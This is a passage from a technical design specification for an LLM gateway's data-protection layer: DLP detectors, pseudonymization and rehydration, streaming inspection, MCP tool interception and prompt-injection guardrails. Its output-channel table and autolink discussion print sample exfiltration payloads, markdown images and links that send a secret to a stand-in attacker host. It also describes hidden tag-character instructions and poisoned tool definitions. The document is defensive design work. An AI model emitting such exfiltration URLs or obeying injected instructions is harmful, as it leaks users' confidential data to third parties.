   split node) reverts the restorations in the affected nodes to the
   surrogate form, and the reparse is repeated once. If the output still
   differs, it is not released: deny in enforcing modes (halt under section
   7.3 for a stream).
6. **Final sink authorization and output DLP.** The sink is checked once
   more for the highest original class and the categories of every value
   restored into this output, under the current epoch, and output DLP
   (section 7) runs on the restored output. A detector hit that lies in a
   value restored for this sink is **expected** and does not count, but only
   if all of the following hold (P0Ab-3):

   - the whole span of the hit lies inside one restored value; a hit that
     begins or ends in the text around it counts;
   - every category that the detector adds is recorded in the mapping, and
     the class it raises to is not above the mapping's original class;
   - the detector does not belong to the secrets or code-secrets family;
   - the sink is cleared, under the current epoch, for that class and those
     categories (the check at the start of this step).

   Every other hit counts as before. A key inside a value that was minted as an
   e-mail address counts, because the mapping does not record that category and
   because secrets always count. The rule needs the positions of the restored
   values in the final text, which step 4 records; if a position is not known
   after serialisation, the hit counts. The earlier text counted every hit in a
   restored value. An e-mail address restored for a user who may see it was then
   redacted again in `transform` mode and stopped the answer in `fail-closed`,
   so rehydration could never succeed, against test 8 of section 14.
7. **Release only approved output**, under the release invariant of section
   3.6 and the bounds of section 7.4.

**Renderer grammars, and the safest first interface.** The gateway models a
sink's renderer explicitly; each sink in `rehydrate_to` declares its
renderer. In the first release that enables `pseudonymize`, rehydration is
done only for sinks whose renderer is **structured plain text**: a client
that displays text as text, does not execute or render HTML, loads no
external images, does not autolink, and does not activate tool calls from
output. For every other renderer (GitHub Flavored Markdown, CommonMark,
chat clients with their own markup, HTML) and for a renderer the gateway
does not know, surrogates are left in place until that renderer's grammar
is modelled, its escaping specified and the adversarial tests of section 14
pass for it. This replaces the earlier proposal for unknown clients ("do
not rehydrate next to non-whitespace"): an unknown renderer gets no
rehydration at all.

**Why the boundary rule and the reparse (PR-crypto-design-4; threat row
P98).** A client autolinker, for example the GitHub Flavored Markdown
extended autolink (GFM 0.29-gfm section 6.9: after a valid domain, "zero or
more non-space non-`<` characters may follow"), does not stop at the
surrogate delimiters `⟦` or `[`, so in
`https://allowed.example/track?u=⟦EMAIL·…⟧` a parser of the surrogate form
can end the URL before the surrogate and call the surrogate plain text,
while the client extends the URL over the restored value and renders a link
that carries an e-mail address to `allowed.example`. The boundary rule of
step 3 refuses that candidate; the reparse of step 5 catches any case the
boundary rule misses, because the client-grammar parse of the restored
output would show a link that was not in the tree before. Section 9.2 lists
bare URLs. This is a parsing rule (G-SEC), not a cryptographic one.

privacy-architecture.md section 4.3 refers to this section; where its
summary lists fewer steps, this section is normative.

### 3.6 Response release state machine (PS-03, PS-04)

Each response (each text stream of it, and each buffered tool call) moves
through these states. A stream loops through them once per segment that
becomes releasable; a `buffer-full` response passes them once.

```text
 receiving --> parsed --> inspected --> reauthorized --> restored --> validated --> approved --> released
     |           |                          ^               ^  |          |           |        (never
     |           |                          |               +--+          |           |        recalled)
     |           |                          |      revert differing       |           |
     |           |                          |      nodes, reparse once    |           |
     |           |                          +---------- epoch changed ----------------+
     |           |                                          |             |
     v           v                                          v             v
   halted <------+------------------------- reparse still differs; detector hit in step 6
 (bound, invalid UTF-8,                       (a sink that is no longer authorized in step 6 reverts
  parse failure, denied by step 2)             the occurrences and repeats steps 5 and 6)

   every state before `released` --> halted: kill switch, end of session, revoked principal,
                                     client gone, upstream error or time-out, internal error
```

| State | Meaning | Next |
|---|---|---|
| `receiving` | Bytes are decoded and parsed incrementally (section 7.4) into the hold buffer | `parsed` when a segment is final; `halted` on a bound or decoding failure |
| `parsed` | Step 1 holds a typed tree for the segment, on the surrogate form | `inspected`; `halted` on a parse failure |
| `inspected` | Step 2 has applied guardrails and tool checks | `reauthorized`; `halted` when a guardrail or a tool check denies and the construct cannot be neutralised (F15) |
| `reauthorized` | Step 3 has chosen the candidates and recorded the epoch | `restored`; a denied candidate keeps its surrogate and is not an error, except where the epoch changed mid-stream in a `fail-closed` scope (section 3.1): `halted` |
| `restored` | Step 4 has encoded the values into their nodes | `validated`, or back to `restored` once after reverting differing nodes (step 5); `halted` if the second reparse still differs |
| `validated` | Step 5 found no structural difference | `approved` after step 6; `restored` with the affected occurrences reverted, once, if the sink is no longer authorized; `halted`, or `restored` with the hit redacted, if output DLP reports a hit that counts (see below) |
| `approved` | Step 6 passed; the epoch recorded in step 3 is checked against the current one immediately before release | `released`, or back to `reauthorized` if the epoch changed |
| `released` | The bytes left the gateway | (final for that segment) |
| `halted` | The stream stops under section 7.3: held text is not released, the upstream request is cancelled, the protocol's error event or a truncated stream is sent. The upstream connection is closed, not pooled (privacy-architecture.md section 11.8) | (final) |

**The two ways step 6 can fail (F15).** They are different and have different
ends. *The sink is no longer authorized* for a restored value: the occurrence
goes back to the surrogate form, which is always safe to show, and steps 5 and 6
run again on the result. *Output DLP reports a hit that counts* (section 3.5,
step 6; an expected hit in a value restored for this sink does not): the text
contains something that must not leave, whether or not it was restored, so putting
surrogates back does not remove it. In `transform` mode the hit is redacted and steps 5 and 6
run again; in `fail-closed` the response halts. If step 6 fails a second time for
any reason, the response halts in both enforcing modes. The earlier text let a
hit outside `fail-closed` pass after a revert.

**Aborts.** Every state before `released` has an exit to `halted` for a kill
switch, the end of the session, a revoked principal, a client that has gone, an
error or time-out upstream, and an internal error. An abort releases nothing that
is held, in every mode, and ends in an outcome record.

**Release invariant (normative).** A byte is released to the client only
when all of these hold: (a) it is outside every held construct and outside
the hold-back of sections 3.3 and 7.1; (b) every possible detector match
that could contain it lies within text already received, because it is at
least the maximum match length of every enabled detector behind the newest
received character, or the stream has ended; (c) its node in the typed parse
is final, so no later character can change its kind under the renderer's
grammar; (d) any value restored into it was authorized under the epoch that
is current at release; and (e) steps 5 and 6 passed for its segment.
Released text is never recalled; when a later decision would need it
recalled, the stream halts (section 7.3), and that is why `buffer-full` is
the default for `confidential` (section 7.4).

## 4. Detectors

### 4.1 Detector families

All detectors run locally. In W1 they are deterministic: patterns,
checksums and context words. ML classifiers (named-entity recognition for
names and addresses) are W2 and are bounded by a per-scope timeout; in both
enforcing modes a timeout or an error of a classifier denies the request (P0Ab-10;
privacy-architecture.md section 4.1).

| Family | Examples | Technique | Precision aids |
|---|---|---|---|
| Secrets | Provider API keys with documented prefixes, cloud access key IDs, private key PEM and OpenSSH headers, JWTs, bearer tokens in headers, connection strings with passwords, webhook URLs with embedded tokens | Prefix patterns per provider; structure checks | Prefix plus length plus charset; checksum where a provider defines one (to confirm per provider) |
| Code secrets | `.env` contents, `password = "..."` assignments in pasted code, cloud credential files, `Authorization:` headers in pasted curl commands | Assignment patterns, file-shape recognition, entropy on the value with a keyword nearby | Entropy alone is a weak signal and is never sufficient on its own for a deny-only decision; it raises the category |
| PII | Email, phone, IP address, national identifiers per country, dates of birth near context words | Patterns per country; checksum where the identifier has one | Country list per org; context words |
| Financial | Payment card numbers, IBAN, BIC/SWIFT codes, US ABA routing numbers | Patterns plus Luhn (cards), ISO 7064 mod-97 (IBAN), the ABA checksum | Checksums remove most false positives on digit runs |
| Names and addresses | Person names, postal addresses | ML (W2) | Low precision on short text; never a sole basis for allowing anything |

Rules that apply to every detector:

- **Values are never recorded.** A finding is the detector name, the entity
  type, the location (message index, JSON path, character offsets) and a
  count. A path leaves the gateway's memory only with names of the typed model;
  a key that a caller chose is written as `*` (P0Ab-14; vault-and-ledger.md
  section 2.2). The same rule as T1 for private keys ([THREAT_MODEL.md](../THREAT_MODEL.md)).
  The value exists only in request memory and, for pseudonymization, in the
  session table.
- **Secrets are never transformed into something reversible.** In a request
  they are denied by the built-in `aegisq.credential-egress` rule, in every
  mode; redacting them is no alternative there (adv-20). In a response and in a
  tool result, which come from outside, they are redacted or stop the stream
  (sections 7.3 and 8.1).
- **Normalisation before matching.** Text is normalised by the one table below,
  with an offset map back to the original, so a redaction removes the original
  span.
- **Linear-time matching.** Patterns run on an engine without backtracking
  (the Rust `regex` crate guarantees linear time), so a crafted prompt cannot
  cause catastrophic backtracking. Patterns are compiled once per policy
  bundle. This is a **G-SEC** item.
- **Encoded content.** W1 does not decode base64, hex or URL encoding inside
  prompts, except a bounded decode of base64 blocks that look like PEM bodies
  or `.env` files, for the secrets family only. Encoded data is a known miss
  (section 4.3).

**The normalisation table (normative, G-SEC; adv-14).** There is one table for
detectors, the DLP window (section 7.1) and the recognition of earlier parts
(data-policy.md section 8.1). It has a version, which is part of the policy
bundle. "Forwarded" is what leaves the gateway, in either direction.

| Characters | For matching | Forwarded |
|---|---|---|
| Compatibility forms (full-width letters, ligatures, styled mathematical letters) | Folded by Unicode NFKC, of a stated Unicode version | Unchanged |
| Lookalike letters of other scripts | Folded by the confusables data of Unicode Technical Standard 39, of a stated version | Unchanged |
| U+00AD, U+034F, U+061C, U+180E, U+200B to U+200F, U+2060 to U+2064, U+FEFF | Removed | Unchanged up to the cap of section 7.1 per run, the rest removed; some scripts and emoji need them |
| Variation selectors U+FE00 to U+FE0F and U+E0100 to U+E01EF | Removed | At most one after a character that is not itself a variation selector; the rest removed |
| Tag characters U+E0000 to U+E007F | Removed, and a hit of `aegisq.padding` | Removed always. Flags of regions such as Scotland lose their form; that is accepted |
| Bidirectional embeddings, overrides and isolates U+202A to U+202E and U+2066 to U+2069 | Removed | Unchanged in requests, removed from responses |
| Whitespace inside runs of digits | Removed | Unchanged |

Tag characters and variation selectors can carry a whole sentence that a person
does not see and a model reads. A detector that removes them for matching and a
gateway that forwards them would inspect one text and send another. What is
removed from the forwarded text is counted (`aegisq.invisible-removed`, a count
and no content), and the detectors run on what is forwarded, after the removal.
In both enforcing modes a removal in a tool definition is a refusal, not a
repair (section 8.2). The surrogate table is not touched by this: a mapping's
key is the exact value (section 2.2.2), as it is after the removal. The table
does not close the channel: letters that the confusables data does not list,
ordinary spaces and punctuation remain (threat rows P22, P99).

### 4.2 Where detectors run

| Point | What is inspected | Primary purpose |
|---|---|---|
| Request to provider | Every string, number and object key of the parsed request, wherever the typed model has one: system prompt, messages, tool results the client sends back, tool definitions, user ids, stop sequences, metadata | Stop data leaving; raise class |
| Response from provider | Every string, number and object key of the parsed response: text output, reasoning, refusals, error messages, ids, model names, token log-probabilities, proposed tool calls, citations and URLs | Stop secrets and exfiltration URLs reaching sinks; guardrails |
| MCP `tools/call` | Arguments | Stop data reaching a tool not cleared for it |
| MCP tool result, `resources/read` | Result content | Keep secrets out of the model context; raise taint |
| RAG ingestion (section 10) | Chunks before embedding | Label chunks; keep restricted text from external embedding APIs |

**Inspected or dropped, nothing else (normative, G-SEC; P0Ab-6).** For every
field of the typed model, in both directions, the model says one of two things:
*inspected*, so the detectors run over it, or *dropped*, so it does not leave the
gateway. A field for which the model says nothing does not exist, and a build
check fails when a field of the model has no entry. In detail:

- **Numbers and object keys count as text.** A card number can be a JSON number,
  and an e-mail address can be a key. Both are inspected in their decimal and
  literal spelling. A hit in a key or number can not be redacted in place; the
  member is dropped, or the request is denied. Numbers whose range the model
  fixes to a few values (a temperature, an index) are checked against the range
  instead.
- **Text in pieces is joined first.** Token log-probabilities repeat the whole
  answer, one token per element, together with alternatives that were not
  chosen. The tokens of the chosen sequence are joined and must be equal to the
  released text; the byte arrays must decode to the same tokens. Alternatives can
  not be joined to anything, so they are dropped wherever output DLP is in
  force. If a value was redacted, restored or neutralised in the text, all
  log-probabilities of that response are dropped. Default in both enforcing
  modes: the request field that asks for them is denied.
- **Reasoning, refusal and error text** is output text. It goes through the same
  pipeline (section 3.5) and nothing is restored in it. Error messages of a
  provider often quote the request; the gateway replaces them by its own text and
  keeps the provider's error code if it is one of the model's values.
- **Ids and model names** are checked against the character set and length of the
  model; a value outside is dropped.
- **An unknown response field is dropped, and counted** by its place in the
  typed model, never by its name (P0Ab-14). It never reaches the client, in any
  mode. Streaming and non-streaming responses are treated alike. If the unknown
  part is not a member of a known object but a whole event, content block or
  choice of an unknown type, its meaning for the rest is unknown, and the
  response is a parse failure: deny, or halt under section 7.3. Unknown
  **request** fields are denied as before (privacy-architecture.md section 5).

### 4.3 Honest limits

DLP helps against accidents. It does not stop a determined insider, who can
split, encode, translate or paraphrase data. It does not stop a model from
describing data it was given. This is why the policy design never lets a
detector miss allow a flow that provenance or taint would deny, unless the org
declared that detector complete for the category (section 2.3), and why
`restricted` scopes rely on labels and deny, not on redaction quality.

## 5. Precision and recall on a labelled corpus

Detector quality is measured, published as numbers, and protected by a
regression gate, as `tests/corpus` does for the scanner today: committed
labels, a pinned baseline of aggregate precision and recall per split, a
holdout split, and CI that fails when a number gets worse, never because it
is below an absolute threshold.

### 5.1 Corpus

A new DLP corpus (proposed location `tests/dlp-corpus/`, created only when
the gateway work starts, not in the frozen 1.0 tree):

- **Synthetic only.** No real personal data and no real secrets. Values come
  from generators: reserved ranges, documented test card numbers that pass
  Luhn, and fake keys with valid provider prefixes and a `TESTONLY` marker in
  the body where the format allows it.
- **Realistic carriers.** Chat transcripts, pasted code, stack traces, CSV
  extracts, emails, support tickets, in several languages, with values
  embedded in context.
- **Adversarial set.** Values split by spaces or newlines, every row of the
  normalisation table (section 4.1), values in object keys, numbers and
  log-probability arrays, base64 and URL encoding, values split across two
  messages, values split across SSE events.
- **Negative set.** Text full of near-misses: order numbers, UUIDs, git
  hashes, version strings, phone-like product codes, Luhn-valid numbers that
  are not cards.
- **Labels.** Per value: file, character span, entity type, family. Labels
  are reviewed by a human before the baseline is pinned (as for the scanner
  corpus, labels written by an agent are marked until spot-checked).

### 5.2 Metrics

| Metric | Definition |
|---|---|
| Span precision | Detected spans that overlap a labelled span of the same type, over all detected spans |
| Span recall | Labelled spans overlapped by a detection of the same type, over all labelled spans |
| Redaction leak rate | Labelled values whose characters survive redaction, in whole or in part (a partial overlap that leaves four digits of a card number counts as a leak) |
| Per-family and per-language breakdown | As above, by family and by carrier language |
| Adversarial recall | Recall on the adversarial set, reported separately so it is never averaged away |
| Latency | Detector time per KiB, p50 and p99, on a reference machine |

`BASELINE.json` for the DLP corpus holds aggregate numbers only, with the
SHA-256 of the corpus and labels it was computed from.

### 5.3 Rehydration fidelity

The mangle rate (section 3.2) depends on the model. It is measured offline
from recorded outputs of each supported model on synthetic prompts that
contain surrogates: exact-hit rate, miss rate by mangle kind (including
check digits a model "corrected"), and false rehydration rate. The false
rate is zero by construction only for exact matching of **tagged**
surrogates. It is not zero for format-shaped surrogates, because the same
value can occur as real text (section 2.2.1), which is why those are not
rehydrated in the MVP. Recorded
outputs become `aegisq policy test` fixtures, so the gate replays them in CI
without calling any provider.

## 6. Multimodal and attachment inspection

The MVP rejects non-text parts in enforcing modes (privacy-architecture.md
section 5). Later waves add bounded parsers. Every parser handles untrusted
input on a security boundary and is a **G-SEC** item with a fuzz target and
a threat-model row before code, as for JAR and OCI in the scanner.

### 6.1 Bounds

The scanner's `binary::Limits` (THREAT_MODEL.md T31: 512 MiB decompressed
per scan, 100,000 entries, 100:1 ratio, depth 3) are sized for offline
scans. The request path needs much tighter, per-request limits. Starting
values to measure:

| Limit | Gateway value (proposal) |
|---|---|
| Attachment size, compressed | 16 MiB |
| Decompressed bytes per request | 64 MiB |
| Entries per archive | 1,000 |
| Compression ratio per member | 100:1, checked while inflating |
| Archive nesting | 2 |
| Text extracted per attachment | 4 MiB |
| Parse time per attachment | 500 ms wall time |

Reaching a limit makes the part uninspectable (section 6.3), never a panic.
Archives are read in memory and never extracted. Encrypted members are not
decrypted and are uninspectable.

### 6.2 Formats

| Format | Approach | Wave |
|---|---|---|
| CSV, TSV | Streaming parse with row, column and cell-size caps. Column-level detection: sample each column, use header names as context, classify the column, then redact or pseudonymize whole columns | W2 |
| JSON, XML attachments | Typed or streaming parse with depth caps. XML entity expansion and external entities disabled | W2 |
| Office documents (zip plus XML) | Zip walker under the caps above, XML text only, no macros, no embedded objects followed | W2 |
| PDF | Text extraction in pure Rust: object count, stream count and decompression ratio capped, no JavaScript, no external references, no fonts beyond what text extraction needs. Image-only pages are uninspectable | W2 |
| Zip, tar, gzip | Same walker design as `binary/archive.rs` and `binary/oci.rs`, under the gateway caps | W2 |
| Images (screenshots, scans) | OCR (section 6.4) | W3 or optional |
| Audio, video | Not inspected | Deferred |

### 6.3 Uninspectable content

A part that cannot be parsed, exceeds a limit, is encrypted, or is of an
unknown type gets the class `max(session taint, scope default for
uninspectable content)`. In both enforcing modes (`transform` and
`fail-closed`) that default is `restricted`, so the part is denied unless the
destination is cleared for `restricted`. Otherwise an attacker could make
content deliberately uninspectable (an encrypted archive) to obtain a lower
class (threat rows P20, G7).

### 6.4 Panics, isolation and OCR

`catch_unwind` contains a panic in AegisQ's Rust code and turns it into
"uninspectable". It does not contain an abort, a stack overflow in a C
library, or memory corruption (PERFORMANCE.md documents this for the
scanner). Therefore:

- Pure-Rust parsers run in process, under the bounds and `catch_unwind`.
- Any parser with C or C++ code (OCR engines in practice) runs out of
  process, in a sandbox with no network, a memory limit, a CPU time limit and
  a syscall filter. A crash or timeout is "uninspectable".
- OCR recall on screenshots, photos and handwriting is low. OCR text is a
  second line like any detector: an image from a `restricted`-tainted session
  is governed by taint, not by what OCR found.

## 7. Streaming DLP on SSE

### 7.1 Sliding window

Detectors need context: a card number, a key with its prefix, a URL with
its query string. For each text stream the gateway keeps a window:

- On each event, the new text is appended to the held tail, detectors run
  over the tail plus the new text, and text that is now further back than
  the longest pattern (W, set per policy bundle; starting value 512
  characters, larger for URLs, section 9) is released to the client. W is
  a lower bound set by the detectors, not a general guarantee: the bounds,
  the release invariant and the termination rules of sections 3.6 and 7.4
  (PS-04) decide what may be released.
- **W counts normalised characters, not raw bytes (proposal answering
  PR-crypto-design-5; threat row P99).** Detectors match the normalised
  text of section 4.1, so the window is measured on it too, and the release
  point is mapped back to the raw stream through the offset map. Measured in
  raw bytes, a key with several zero-width characters after each of its
  characters fills the window before its tail arrives, its prefix is
  released, and the detector never sees the whole key.
- **Runs of characters that normalise away are capped.** A run of more than
  a set number of characters that normalisation removes (zero-width
  characters, joiners, variation selectors; starting value 16) inside a
  token is itself a detector hit (`aegisq.padding`): it raises the
  stream's suspicion and, in enforcing modes, halts the stream under 7.3
  in scopes tainted above `public`. The raw bytes held for one window are
  also bounded (starting value 8 times W in bytes); reaching that bound
  halts the stream under 7.3 in enforcing modes instead of releasing
  uninspected text. The cap values and the hit's outcome are open questions
  for the P0a security reviewer; the DLP corpus (section 5.1) gains padded
  cases (zero-width, joiner and variation-selector padding inside keys,
  card numbers and URLs) with the baseline gate.
- The release point never falls inside a detected span or an open markdown
  link or image construct.
- The rehydration hold-back (section 3.3) and the DLP window share one buffer;
  the larger requirement wins.

### 7.2 Latency budget

The design targets in privacy-architecture.md section 10 apply. For
streaming:

| Item | Target (to measure) |
|---|---|
| Processing time per SSE event | p99 under 2 ms for regex and checksum detectors |
| Added time to first visible token | No more than one window of text |
| Steady-state delay | The window: the client sees text about W normalised characters behind the provider |

Scopes choose one of two delivery modes:

| Mode | Behaviour | Use |
|---|---|---|
| `window` | Stream through the sliding window | Default for `public` and `internal` sessions in which nothing is rehydrated |
| `buffer-full` | Collect the whole response (within the bounds of section 7.4), inspect, then send it (as a single response or replayed as SSE) | **Default for sessions tainted `confidential` or `restricted` and for every response into which a value may be rehydrated** (PS-04), until the streaming path passes the adversarial tests of section 14; scopes that cannot accept partial delivery |

**A secret detector never drops out because of the mode (P0Ab-8).** If an
enabled detector of the secrets or code-secrets family has no declared maximum
match length, every response is delivered `buffer-full`, whatever mode the scope
chose; the decision record says why. For a detector of another family without a
bound, `window` stays possible, and `policy lint` reports for each scope every
enabled detector that does not run in it, by name. A detector that does not run
is never silent. The earlier text ran such detectors "only in `buffer-full`
responses", so in the default mode for `internal` sessions they did not run and
nobody was told.

A scope may choose `window` for `confidential` sessions only after those
tests pass for the gateway release and the renderer in use, and only by a
written change to its policy; the default does not change by itself.

### 7.3 Halting mid-stream

Text already released cannot be recalled. When inspection triggers a deny
mid-stream (a secret in output, an exfiltration URL in a `fail-closed`
scope, a parse error, a buffer bug):

1. The held window, which contains the offending span, is not released.
2. The gateway sends the protocol's error event where the API defines one
   (Anthropic Messages defines an `error` event; the OpenAI Chat Completions
   equivalent is to confirm per API version). Otherwise it closes the stream
   without the normal end marker (for OpenAI, `data: [DONE]`), so the client
   sees a truncated stream, not a normal finish.
3. The gateway cancels the upstream request, so the provider stops
   generating.
4. The audit record notes that a partial response was delivered, and the
   rule ID. It records no byte, character or token count of what was
   delivered: a length of a response, like any length of content, is not
   recorded (PR-arch-3; threat row P64).

What the client sees depends on its SDK: some raise an error, some return
the partial text as if complete (behaviour to confirm per SDK). This is why
`buffer-full` exists. Where a guardrail can neutralise rather than halt (for
example rewriting an image URL, section 9), it does so and the stream
continues.

### 7.4 Bounded streaming parser and termination (normative, G-SEC; PS-04)

A 512-character sliding window is no general guarantee: URLs, encoded
content, contextual classifiers and late-closing markup can need more
context than any fixed window, and an attacker controls how long they are.
The response path is therefore a bounded, stateful parser with explicit
limits, and reaching any limit terminates the stream instead of releasing
uninspected text. Starting values, to measure (each is per response unless
stated):

| Limit | Starting value | On exceeding it |
|---|---|---|
| Decoded response body, non-streaming (after `Content-Encoding`) | 8 MiB | Deny |
| Decompression ratio while inflating | 100:1 | Deny |
| Decoded text over all streams of one streaming response | 8 MiB | Halt (7.3) |
| One SSE line, and one event's data | 256 KiB | Halt |
| Text streams per response (choices times content blocks) | 16 | Halt |
| Tool calls per response; arguments per tool call | 32; 64 KiB (section 3.3) | Halt |
| JSON nesting depth in an event or in tool arguments | 64 | Halt |
| One open markup construct whose meaning depends on its closing delimiter (link, image, raw HTML tag, autolink), held until it closes | 2 KiB normalised characters | Neutralise the construct as inert text if the scope allows (section 9.2), otherwise halt |
| One URL | 2 KiB (section 9.2) | Neutralise as inert text |
| A detector's maximum match length | Declared by each detector; W is at least the largest declared length of the enabled detectors | An enabled detector of the secrets or code-secrets family without a declared bound makes every response `buffer-full`; any other one without a bound does not run in `window`, and lint reports it (section 7.2, P0Ab-8) |
| Hold buffer per text stream | max(W, construct bound, URL bound, longest live surrogate) normalised characters; raw bytes at most 8 times that | Halt |
| Concurrent streams | 16 per principal, 1,000 per replica | A new stream beyond a limit is refused (deny), never served with smaller bounds |
| Buffer memory | 32 MiB per principal, 256 MiB per replica, counted by reservation (below) | The response is not started (deny, before the request is sent) |
| Time | 60 s without an event; 10 minutes per response | Halt |

Behaviour on incomplete or invalid input:

- **UTF-8.** A code point split across events or TCP reads is held (at most
  3 bytes) until it completes. An invalid sequence (RFC 3629 section 3:
  overlong forms, surrogates, bytes that cannot start or continue a
  sequence) is a parse failure: halt in enforcing modes. It is never
  replaced by U+FFFD and released, because the replaced text is not what
  the detectors would have seen.
- **SSE.** The event-stream parser (WHATWG HTML section 9.2.5) keeps its
  state across reads: a line or field split between reads is joined before
  it is parsed, and an event is processed only when its terminating blank
  line has arrived. A stream that ends inside an event discards that event
  and is treated as a truncated stream (halt).
- **JSON.** Each event's `data` must be one complete JSON value of the
  provider's schema, parsed with the depth and size limits above; an
  incomplete value, an unknown event type or an unknown block type is a parse
  failure (halt). An unknown member of a known object is dropped and counted, as
  in a response that is not streamed (section 4.2, P0Ab-6). Streamed
  tool-call argument fragments are joined and parsed only when the call is
  complete (section 3.3).
- **Markup.** Constructs are tracked across events with the renderer's
  grammar (section 3.5). A construct still open at the end of the stream is
  released, if at all, as escaped inert text, never as an active construct,
  and nothing inside it is rehydrated.
- **Concurrent streams.** Each text stream has its own parser state and
  hold buffer; streams of one response share the response-wide limits, and
  streams of one session share the namespace (section 2.2.2), so a mapping
  state change is seen by all of them through the authorization epoch.

**Reserving memory (s1-7).** The limits above add up to more than a replica has:
1,000 responses of 8 MiB each need about 8 GB, not 256 MiB. A counter that is
checked only when a buffer grows therefore ends with a full replica and no rule
for which stream has to stop. So the gateway reserves the worst case at
admission, before the intent is written and the request is sent. The worst case
is the sum of everything the limits allow to be held at the same time (r1-11):

| Buffer | Windowed response | `buffer-full` response |
|---|---|---|
| Text | 16 streams of 2,048 held characters, 8 raw bytes each: 256 KiB | 8 MiB |
| Tool arguments, always buffered whole | 32 calls of 64 KiB: 2 MiB | 2 MiB |
| One event being received | 256 KiB | 256 KiB |
| Sum | 2.5 MiB | 10.25 MiB |

The reservation counts against the principal and the replica and is given back at
the end. With these values one principal can hold 3 buffered or 12 windowed
responses at a time, and a replica 24 or 102; so the memory, not the count of
concurrent streams in the table above, is the tighter limit. The earlier numbers
(4 and 32 buffered responses) left out tool arguments and the event. The working
copies of the inspection (normalised text, offset map, typed tree, restored text)
are not in the table. The implementation measures them, adds them as a stated
factor, and lowers the counts accordingly. A principal that uses up its own
share stops its own next request and nobody else's. If memory runs short all the
same, the stream that asks for more than it reserved is the one that halts, never
another. Requests have their own limits (privacy-architecture.md section 5.1).

**Termination.** On any limit or failure above: the held text is not
released, the gateway cancels the upstream request, and the client receives
the protocol's error event or a truncated stream (section 7.3); the
decision record names the limit that was reached and records no length,
count of characters or other size of content (PR-arch-3). In `observe` and
`warn`, the same limits apply to the gateway's own memory: a response that
exceeds them is cut off, never buffered without bound.

Released text is never recalled, so the release invariant of section 3.6
decides what may leave; `buffer-full` (section 7.2) is the default wherever
recall would be needed to keep a guarantee.

## 8. MCP and tool-call interception

privacy-architecture.md section 4.2 gives the per-message table. This
section adds the data-protection rules.

### 8.1 Both directions are inspected

- **Arguments** (model to tool): buffered whole, parsed against the input
  schema **pinned at approval** (section 8.2), never the schema the server
  currently declares, which the server controls (unknown properties are
  rejected, as for provider APIs), run through the detectors, and checked against the tool's sink
  clearance and the session taint. Surrogates follow section 3.4.
- **Results** (tool to model): parsed, run through the detectors, secrets
  redacted before they enter the model context, new values pseudonymized or
  redacted, session taint raised by the tool's declared output class, and
  the result marked as a possible indirect prompt-injection source.

### 8.2 Tool allow-lists

A tool is identified by (MCP server identity, tool name). The policy lists,
per principal and project, which tools may be called, each with:

| Attribute | Meaning |
|---|---|
| `clearance` | Highest class its arguments may carry |
| `output_class` | Class its results raise the session taint to |
| `egress` | `none` (local computation), `fixed` (calls a known set of hosts), `open` (can reach any URL: web fetch, HTTP request, email, chat posting) |
| `rehydrate` | Whether surrogates may be rehydrated into its arguments |

Tools with `egress = open` are cleared for `public` by default. A web-fetch
tool in a session tainted `confidential` is denied unless a rule says
otherwise, because it is a general exfiltration channel. Provider-executed
tools (a provider's own web search or fetch, enabled by a request field) are
treated as `egress = open` tools and are denied by default
(privacy-architecture.md section 5).

**Tool-definition pinning (threat rows P43, P44, G19).** At approval, the
gateway pins a SHA-256 over a stated serialisation of the whole tool
definition: name, description, `inputSchema` (including property
descriptions and titles) and annotations. The server's `initialize` answer is
pinned in the same way (adv-23; privacy-architecture.md section 4.2): its free
text reaches the model as well. An unkeyed hash is fine here: this
is the integrity of public data, not hiding.

**Which serialisation (open; r1-12).** The requirement: two gateways, and two
versions of one, compute the same value for the same definition, and no two
different definitions have the same serialisation. The restricted form of
vault-and-ledger.md section 2.4.1 can not be used as it is, because a tool schema
contains JSON numbers (`minimum`, `maxLength`) and that form forbids them. The
options, for the reviewer: (a) the exact bytes of the definition as received,
where the transport gives them; the simplest, and every reordering by the server
counts as drift; (b) RFC 8785 without the restriction, with every number that is
not exactly representable as an IEEE 754 double refused; (c) RFC 8785 after
numbers were turned into strings by a stated rule. Until one is chosen, (a)
applies, because it can only report too much drift. In every option duplicate
member names, lone surrogates and characters that section 4.1 removes make the
definition refused.
 On `tools/list`, any change is
drift and removes the tool until it is re-approved, in every mode (injected
instructions can sit in any of those fields). The pinned schema is the one
used for argument checks. A tool name offered by two of a principal's
servers is refused (tool shadowing) until the policy names which server
provides it.

### 8.3 Secret brokering for tools

Tools need credentials (a CRM token, a database password). The rules match
credential brokering for providers (privacy-architecture.md section 7):

- No token passthrough: the client's inbound credential, and any token
  issued to the gateway for its own use, are never forwarded upstream to an
  MCP server. Each tool has its own credential, scoped to that tool, and
  selected by (tenant, destination, principal); per-user delegated tokens are
  used where the tool supports them (threat rows P45, P9). The MCP
  authorization specification's guidance on token passthrough is a reference
  to confirm.
- Credentials never appear in the model context, in tool definitions or in
  tool arguments. The model calls the tool by name; the gateway adds the
  credential when it forwards the call to an HTTP MCP server (header or
  transport auth), fetched from the vault or an external secret manager.
- A credential-shaped value in model-proposed arguments is denied by
  `aegisq.credential-egress`, whoever it is for.
- Tool results are scanned for secrets (a tool that echoes its own token, an
  error message with a connection string) and those are redacted before the
  model sees them.
- stdio MCP servers run as child processes of the host, outside the gateway.
  The gateway cannot broker their secrets or see their calls unless the host
  launches them through an AegisQ wrapper, which is deferred. AIBOM discovery
  reports them.

## 9. Prompt-injection and indirect-exfiltration guardrails

### 9.1 Approach

The design does not depend on detecting prompt injection. Injection
classifiers are unreliable against adaptive attackers. Instead it limits
what a model can do with data once its instructions are subverted, using
taint and sink clearance. An optional injection classifier can add a signal
(raise suspicion, move the session to a stricter mode), but it is never the
only basis for allowing anything.

### 9.2 Output channels and rules

| Channel | Example | Rule |
|---|---|---|
| Markdown image | `![x](https://evil.example/p?d=SECRET)` rendered by the client, which fetches the URL | Image targets are allowed only to hosts on the image allow-list. Others are rewritten to an inert placeholder in every enforcing mode |
| Markdown or HTML link | `[click](https://evil.example/?q=...)` | Links to hosts off the link allow-list keep their text and lose the URL, or the URL is shown as inert text, per scope |
| Query parameters and fragments | Data in `?q=` or `#...` on an allowed host | When the session is tainted above `public`, query strings and fragments on links and images are stripped unless the exact host and path are listed with parameters allowed |
| Hostnames | `secret-in-subdomain.evil.example` | Host allow-lists are exact hosts, never suffix patterns |
| HTML and data URIs | `<img src=...>`, `data:` URIs | Raw HTML image and script tags and `data:` URIs in output are neutralised |
| Tool calls | `http_get(url=...)`, `send_email(to=...)` | Section 8: clearance against taint, `egress = open` tools restricted |
| Surrogates in URLs | A surrogate inside a URL | Never rehydrated (section 3.1) |
